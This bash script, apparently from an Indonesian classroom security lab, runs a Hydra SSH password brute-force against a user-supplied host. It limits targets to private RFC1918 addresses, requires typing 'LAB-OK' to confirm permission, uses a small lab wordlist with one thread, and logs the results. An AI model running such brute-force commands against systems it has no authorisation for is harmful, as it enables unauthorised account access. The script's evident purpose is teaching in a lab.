#!/usr/bin/env bash
set -euo pipefail

is_private_ipv4() {
  local ip="$1" a b c d extra
  IFS=. read -r a b c d extra <<< "$ip"
  [[ -z "${extra:-}" ]] || return 1
  for octet in "$a" "$b" "$c" "$d"; do
    [[ "$octet" =~ ^[0-9]{1,3}$ ]] || return 1
    (( 10#$octet <= 255 )) || return 1
  done
  (( (10#$a == 10) || (10#$a == 192 && 10#$b == 168) || (10#$a == 172 && 10#$b >= 16 && 10#$b <= 31) ))
}

WORDLIST="$(dirname "$0")/wordlist-lab.txt"
[[ -f "$WORDLIST" ]] || { echo "Wordlist belum ada. Jalankan 02_make_lab_wordlist.sh"; exit 1; }
read -r -p "IP privat target LAB milik kelompok: " TARGET
if ! is_private_ipv4 "$TARGET"; then
  echo "Ditolak: masukkan IPv4 privat RFC1918 (10/8, 172.16/12, atau 192.168/16)."
  exit 1
fi
read -r -p "Konfirmasi target ini milik kelompok dan diizinkan diuji? Ketik LAB-OK: " CONFIRM
[[ "$CONFIRM" == "LAB-OK" ]] || { echo "Dibatalkan."; exit 1; }
read -r -p "Username uji [testuser]: " USERNAME
USERNAME="${USERNAME:-testuser}"
[[ "$USERNAME" =~ ^[a-z_][a-z0-9_-]*[$]?$ ]] || { echo "Format username tidak valid."; exit 1; }

OUT="hydra-${TARGET}-$(date +%Y%m%d-%H%M%S).txt"
echo "Target: $TARGET | user: $USERNAME | wordlist: $WORDLIST" | tee "$OUT"
# Uji dibatasi pada wordlist lab kecil dan satu thread.
# Jalankan hanya terhadap server SSH lab yang kamu miliki/diizinkan.
time hydra -l "$USERNAME" -P "$WORDLIST" "ssh://${TARGET}" -t 1 -W 3 -V 2>&1 | tee -a "$OUT"
echo "Hasil tersimpan di $OUT"
